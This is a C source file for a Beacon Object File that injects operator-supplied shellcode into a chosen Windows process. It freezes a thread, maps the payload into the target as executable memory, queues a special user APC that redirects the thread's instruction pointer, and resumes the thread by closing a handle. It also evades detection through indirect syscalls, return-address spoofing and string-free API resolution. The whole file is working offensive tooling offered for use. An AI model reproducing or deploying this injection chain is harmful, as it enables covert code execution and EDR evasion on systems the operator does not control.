/*
 * thread-state-warp -- ThreadStateChange per-thread freeze + APC CONTEXT.Rip
 *                      redirect + handle-close implicit resume.
 *
 * Novel primitive chain (3 undocumented behaviors):
 *
 *   1. ThreadStateChange per-thread freeze: NtCreateThreadStateChange creates
 *      a ThreadStateChange object (PspThreadStateChangeType, distinct from
 *      ProcessStateChange). NtChangeThreadState action=0 freezes a SINGLE
 *      thread via PsFreezeThread -> KeFreezeSingleThread -> KiSuspendThread.
 *      Like PsFreezeProcess, PsFreezeThread uses the scheduler-level freeze
 *      primitive rather than PspSuspendThread, so it does NOT generate
 *      EtwTiLogSuspendResumeThread per-thread events.
 *
 *   2. APC CONTEXT.Rip redirect: Queue a special user APC (flag=1) via
 *      NtQueueApcThreadEx2 on the frozen thread. The APC routine is an
 *      8-byte position-independent stub that writes RCX (SysArg1 = shellcode
 *      address) into the CONTEXT.Rip field at [R9+0xF8]. When the APC fires,
 *      NtContinueEx restores the modified CONTEXT, redirecting execution to
 *      shellcode in the mapped section. No NtSetContextThread needed.
 *
 *   3. Handle-close implicit resume: Instead of calling explicit thaw, simply
 *      close the ThreadStateChange handle via NtClose. When the last reference
 *      drops, the kernel rundown routine automatically thaws the thread. The
 *      thread resumes, finds the queued special user APC, and fires it
 *      immediately. Resume through object rundown may differ from explicit
 *      thaw in ETW-TI event attribution.
 *
 * Key differentiator from stasis-inject: Per-thread granularity (only the
 * target thread is affected). No NtSetContextThread. Resume via handle close
 * instead of explicit thaw API.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue). NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int:    target PID
 *   2. binary: shellcode payload
 *
 * Win10 20H1+ / Win11 (ThreadStateChange available since 20H1). x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format. */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtCreateThreadStateChange     0x85b4049au
#define H_NtChangeThreadState           0x85f9e486u
#define H_NtQueueApcThreadEx2           0x9785cc67u
#define H_NtGetNextThread               0x8f8000feu
#define H_NtOpenProcess                 0x5003c058u

/* NtCreateSection, NtMapViewOfSection, NtUnmapViewOfSection, NtClose
 * already defined in resolve.h */

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _TSW_OBJECT_ATTRIBUTES {
    ULONG  Length;
    HANDLE RootDirectory;
    PVOID  ObjectName;
    ULONG  Attributes;
    PVOID  SecurityDescriptor;
    PVOID  SecurityQualityOfService;
} TSW_OBJECT_ATTRIBUTES;

typedef struct _TSW_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} TSW_CLIENT_ID;

/* Section constants */
#define TSW_SEC_COMMIT                      0x08000000u
#define TSW_PAGE_READWRITE                  0x04u
#define TSW_PAGE_EXECUTE_READ               0x20u
#define TSW_SECTION_MAP_READ                0x0004u
#define TSW_SECTION_MAP_WRITE               0x0002u
#define TSW_SECTION_MAP_EXECUTE             0x0008u

/* Process access rights */
#define TSW_PROCESS_VM_OPERATION            0x0008u
#define TSW_PROCESS_QUERY_INFORMATION       0x0400u

/* Thread access rights for NtGetNextThread */
#define TSW_THREAD_SET_CONTEXT              0x0010u
#define TSW_THREAD_GET_CONTEXT              0x0008u
#define TSW_THREAD_ALERT                    0x0004u
#define TSW_THREAD_SUSPEND_RESUME           0x0002u

/* NtCreateThreadStateChange desired access */
#define TSW_THREAD_STATE_CHANGE_STATE       0x0001u

/* NtChangeThreadState action */
#define TSW_THREAD_STATE_CHANGE_SUSPEND     0u

/* MEM constants */
#define TSW_MEM_COMMIT                      0x00001000u
#define TSW_MEM_RESERVE                     0x00002000u
#define TSW_MEM_RELEASE                     0x00008000u

/* NtQueueApcThreadEx2 special user APC flag */
#define TSW_QUEUE_USER_APC_SPECIAL          0x01u

/* ViewShare / ViewUnmap */
#define TSW_VIEW_SHARE                      1u
#define TSW_VIEW_UNMAP                      2u

/* CONTEXT.Rip offset for x64 CONTEXT structure:
 * CONTEXT.Rip is at offset 0xF8 relative to the start of CONTEXT.
 * In the APC callback, R9 points to the CONTEXT structure. */
#define TSW_CONTEXT_RIP_OFFSET              0xF8u

/* ======================================================================
 * Shellcode redirect stub (position-independent, 8 bytes)
 *
 * When the special user APC fires:
 *   RCX = ApcRoutine parameter (SysArg1 = shellcode address)
 *   R9  = pointer to CONTEXT structure
 *
 * The stub writes RCX into [R9 + 0xF8] (CONTEXT.Rip), then returns.
 * NtContinueEx restores the modified CONTEXT, jumping to shellcode.
 *
 * Machine code (Intel syntax):
 *   49 89 89 F8 00 00 00    mov [r9+0xF8], rcx
 *   C3                      ret
 *
 * Total: 8 bytes.
 * ====================================================================== */

static const BYTE g_rip_stub[] = {
    0x49, 0x89, 0x89, 0xF8, 0x00, 0x00, 0x00,  /* mov [r9+0xF8], rcx */
    0xC3                                         /* ret */
};

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * do_inject -- ThreadStateChange freeze + APC redirect + handle-close
 *              resume injection chain.
 *
 *  1. NtOpenProcess with minimal access rights.
 *  2. NtGetNextThread to find a thread in the target process.
 *  3. NtCreateThreadStateChange to create a state change object.
 *  4. NtChangeThreadState action=0 to freeze the target thread.
 *  5. NtCreateSection (pagefile-backed, SEC_COMMIT).
 *  6. Map local RW view, write redirect stub + shellcode.
 *  7. Unmap local RW view.
 *  8. Map remote RX view in target process.
 *  9. NtQueueApcThreadEx2 (flag=1, special user APC):
 *       APC routine = stub address in remote RX view.
 *       SysArg1 = shellcode address (stub + 8 bytes) in remote RX view.
 *  10. NtClose the ThreadStateChange handle. Object refcount drops to
 *      zero; kernel rundown routine auto-thaws the thread.
 *  11. Thread resumes, special APC fires, CONTEXT.Rip redirected to
 *      shellcode.
 * ====================================================================== */

static int do_inject(
    SC_ENTRY *sc_open,     /* NtOpenProcess */
    SC_ENTRY *sc_next,     /* NtGetNextThread */
    SC_ENTRY *sc_tsc,      /* NtCreateThreadStateChange */
    SC_ENTRY *sc_cts,      /* NtChangeThreadState */
    SC_ENTRY *sc_csec,     /* NtCreateSection */
    SC_ENTRY *sc_map,      /* NtMapViewOfSection */
    SC_ENTRY *sc_unmap,    /* NtUnmapViewOfSection */
    SC_ENTRY *sc_qapc,     /* NtQueueApcThreadEx2 */
    SC_ENTRY *sc_cl,       /* NtClose */
    DWORD     pid,
    const BYTE *shellcode,
    DWORD     scLen)
{
    NTSTATUS st;

    HANDLE hProc       = NULL;
    HANDLE hThread     = NULL;
    HANDLE hStateChg   = NULL;
    HANDLE hSection    = NULL;
    PVOID  localView   = NULL;
    PVOID  remoteView  = NULL;
    SIZE_T viewSize    = 0;
    SIZE_T payloadSize;
    LARGE_INTEGER secSize;
    TSW_OBJECT_ATTRIBUTES oa;
    TSW_CLIENT_ID cid;

    /* Payload = redirect stub (8 bytes) + shellcode.
     * Round up to page boundary for section mapping. */
    payloadSize = (SIZE_T)(sizeof(g_rip_stub) + scLen);
    secSize.QuadPart = (LONGLONG)((payloadSize + 0xFFF) & ~(SIZE_T)0xFFF);

    /* ---- Step 1: Open target process ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;

    st = ISYSCALL4(sc_open,
        &hProc,
        (ULONG_PTR)(TSW_PROCESS_VM_OPERATION | TSW_PROCESS_QUERY_INFORMATION),
        &oa,
        &cid);

    if (!NT_SUCCESS(st) || !hProc) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "open proc 0x%08x"), (unsigned)st);
        return 0;
    }

    /* ---- Step 2: Get first thread in target process ---- */
    st = ISYSCALL6(sc_next,
        hProc,
        (ULONG_PTR)NULL,  /* PreviousThread = NULL -> first thread */
        (ULONG_PTR)(TSW_THREAD_SET_CONTEXT | TSW_THREAD_ALERT),
        (ULONG_PTR)0,     /* HandleAttributes */
        (ULONG_PTR)0,     /* Flags */
        &hThread);

    if (!NT_SUCCESS(st) || !hThread) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "get thread 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 3: Create ThreadStateChange object ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    st = ISYSCALL4(sc_tsc,
        &hStateChg,
        (ULONG_PTR)TSW_THREAD_STATE_CHANGE_STATE,
        &oa,
        hThread);

    if (!NT_SUCCESS(st) || !hStateChg) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "state change 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 4: Freeze the target thread ----
     * NtChangeThreadState action=0 -> PsFreezeThread ->
     * KeFreezeSingleThread -> KiSuspendThread.
     * Uses scheduler-level freeze (no EtwTiLogSuspendResumeThread). */
    st = ISYSCALL4(sc_cts,
        hStateChg,
        hThread,
        (ULONG_PTR)TSW_THREAD_STATE_CHANGE_SUSPEND,
        (ULONG_PTR)0);  /* Reserved */

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "freeze 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 5: Create pagefile-backed section ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    st = ISYSCALL7(sc_csec,
        &hSection,
        (ULONG_PTR)(TSW_SECTION_MAP_READ | TSW_SECTION_MAP_WRITE |
                     TSW_SECTION_MAP_EXECUTE),
        &oa,
        &secSize,
        (ULONG_PTR)TSW_PAGE_READWRITE,
        (ULONG_PTR)TSW_SEC_COMMIT,
        (ULONG_PTR)NULL);  /* FileHandle = NULL (pagefile-backed) */

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "section 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 6: Map local RW view, write stub + shellcode ---- */
    localView = NULL;
    viewSize  = 0;

    st = ISYSCALL10(sc_map,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* CurrentProcess */
        &localView,
        (ULONG_PTR)0,                /* ZeroBits */
        (ULONG_PTR)0,                /* CommitSize */
        (ULONG_PTR)NULL,             /* SectionOffset */
        &viewSize,
        (ULONG_PTR)TSW_VIEW_UNMAP,   /* InheritDisposition = ViewUnmap */
        (ULONG_PTR)0,                /* AllocationType */
        (ULONG_PTR)TSW_PAGE_READWRITE);

    if (!NT_SUCCESS(st) || !localView) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "local map 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* Write the redirect stub at offset 0 */
    bof_cpy((volatile BYTE *)localView, g_rip_stub, sizeof(g_rip_stub));

    /* Write shellcode immediately after the stub */
    bof_cpy((volatile BYTE *)((BYTE *)localView + sizeof(g_rip_stub)),
            shellcode, (SIZE_T)scLen);

    /* ---- Step 7: Unmap local RW view ---- */
    st = ISYSCALL2(sc_unmap,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* CurrentProcess */
        localView);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "unmap local 0x%08x"), (unsigned)st);
        localView = NULL;  /* Prevent double unmap */
        goto cleanup;
    }
    localView = NULL;

    /* ---- Step 8: Map remote RX view in target process ---- */
    remoteView = NULL;
    viewSize   = 0;

    st = ISYSCALL10(sc_map,
        hSection,
        hProc,
        &remoteView,
        (ULONG_PTR)0,                /* ZeroBits */
        (ULONG_PTR)0,                /* CommitSize */
        (ULONG_PTR)NULL,             /* SectionOffset */
        &viewSize,
        (ULONG_PTR)TSW_VIEW_UNMAP,   /* InheritDisposition = ViewUnmap */
        (ULONG_PTR)0,                /* AllocationType */
        (ULONG_PTR)TSW_PAGE_EXECUTE_READ);

    if (!NT_SUCCESS(st) || !remoteView) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "remote map 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 9: Queue special user APC ----
     * NtQueueApcThreadEx2(ThreadHandle, Flags, ApcRoutine,
     *                     SysArg1, SysArg2, SysArg3)
     *
     * Flags = 0x01 (QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC)
     * ApcRoutine = address of redirect stub in remote RX view
     * SysArg1 = address of shellcode (stub + 8) in remote RX view
     * SysArg2 = 0 (unused)
     * SysArg3 = 0 (unused)
     *
     * When the APC fires, the stub receives:
     *   RCX = SysArg1 (shellcode address)
     *   R9  = pointer to CONTEXT structure
     * The stub writes RCX -> [R9 + 0xF8] (CONTEXT.Rip), then returns.
     * NtContinueEx picks up the modified CONTEXT and jumps to shellcode. */
    {
        PVOID stubAddr = remoteView;
        PVOID scAddr   = (PVOID)((BYTE *)remoteView + sizeof(g_rip_stub));

        st = ISYSCALL6(sc_qapc,
            hThread,
            (ULONG_PTR)TSW_QUEUE_USER_APC_SPECIAL,
            stubAddr,
            scAddr,
            (ULONG_PTR)0,  /* SysArg2 */
            (ULONG_PTR)0); /* SysArg3 */

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "apc 0x%08x"), (unsigned)st);
            goto cleanup;
        }
    }

    /* ---- Step 10: Close ThreadStateChange handle ----
     * Object refcount drops to zero -> kernel rundown ->
     * auto-thaw the thread. Thread resumes, special APC fires
     * immediately, CONTEXT.Rip redirected to shellcode. */
    ISYSCALL1(sc_cl, hStateChg);
    hStateChg = NULL;

    /* ---- Success ---- */
    BeaconPrintf(CALLBACK_OUTPUT, "ok pid=%u sc=%u",
                 (unsigned)pid, (unsigned)scLen);

    /* Close remaining handles */
    if (hSection) ISYSCALL1(sc_cl, hSection);
    if (hThread)  ISYSCALL1(sc_cl, hThread);
    if (hProc)    ISYSCALL1(sc_cl, hProc);
    return 1;

cleanup:
    /* Error cleanup -- close all handles in reverse order. */
    if (localView)  ISYSCALL2(sc_unmap, (ULONG_PTR)((HANDLE)(LONG_PTR)-1), localView);
    if (hStateChg)  ISYSCALL1(sc_cl, hStateChg);
    if (hSection)   ISYSCALL1(sc_cl, hSection);
    if (hThread)    ISYSCALL1(sc_cl, hThread);
    if (hProc)      ISYSCALL1(sc_cl, hProc);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    DWORD    pid;
    char    *shellcode  = NULL;
    int      scLen      = 0;

    PVOID    ntdll = NULL;

    SC_ENTRY sc_open;    /* NtOpenProcess */
    SC_ENTRY sc_next;    /* NtGetNextThread */
    SC_ENTRY sc_tsc;     /* NtCreateThreadStateChange */
    SC_ENTRY sc_cts;     /* NtChangeThreadState */
    SC_ENTRY sc_csec;    /* NtCreateSection */
    SC_ENTRY sc_map;     /* NtMapViewOfSection */
    SC_ENTRY sc_unmap;   /* NtUnmapViewOfSection */
    SC_ENTRY sc_qapc;    /* NtQueueApcThreadEx2 */
    SC_ENTRY sc_cl;      /* NtClose */

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    pid = (DWORD)BeaconDataInt(&parser);

    if (pid == 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    shellcode = BeaconDataExtract(&parser, &scLen);
    if (!shellcode || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no payload");
        g_init = 0; return;
    }

    if ((DWORD)scLen > (16u * 1024u * 1024u)) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "module");
        g_init = 0; return;
    }

    /* ---- Resolve all NT syscall entries via Hell's Hall ---- */
    if (!sc_resolve(ntdll, H_NtOpenProcess, &sc_open) ||
        !sc_resolve(ntdll, H_NtGetNextThread, &sc_next) ||
        !sc_resolve(ntdll, H_NtCreateThreadStateChange, &sc_tsc) ||
        !sc_resolve(ntdll, H_NtChangeThreadState, &sc_cts) ||
        !sc_resolve(ntdll, H_NtCreateSection, &sc_csec) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection, &sc_map) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_unmap) ||
        !sc_resolve(ntdll, H_NtQueueApcThreadEx2, &sc_qapc) ||
        !sc_resolve(ntdll, H_NtClose, &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "resolve");
        g_init = 0; return;
    }

    /* ---- Initialize indirect syscall gadget + return-address spoof ---- */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Execute injection chain ---- */
    do_inject(
        &sc_open, &sc_next, &sc_tsc, &sc_cts,
        &sc_csec, &sc_map, &sc_unmap, &sc_qapc, &sc_cl,
        pid, (const BYTE *)shellcode, (DWORD)scLen);

    g_init = 0;
    }
#endif /* _WIN64 */
}
